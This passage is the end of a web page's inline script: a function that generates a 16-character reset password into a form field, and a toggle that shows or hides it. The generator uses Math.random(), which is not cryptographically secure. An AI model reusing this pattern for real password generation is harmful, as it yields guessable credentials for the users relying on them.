    const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnpqrstuvwxyz23456789!@#$%^&*';
    let pass = '';
    for (let i = 0; i < 16; i++) {
        pass += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    document.getElementById('reset_pass_input').value = pass;
}

function showPassword() {
    const inp = document.getElementById('reset_pass_input');
    inp.type = inp.type === 'text' ? 'password' : 'text';
    inp.focus();
}
</script>

</body>
</html>
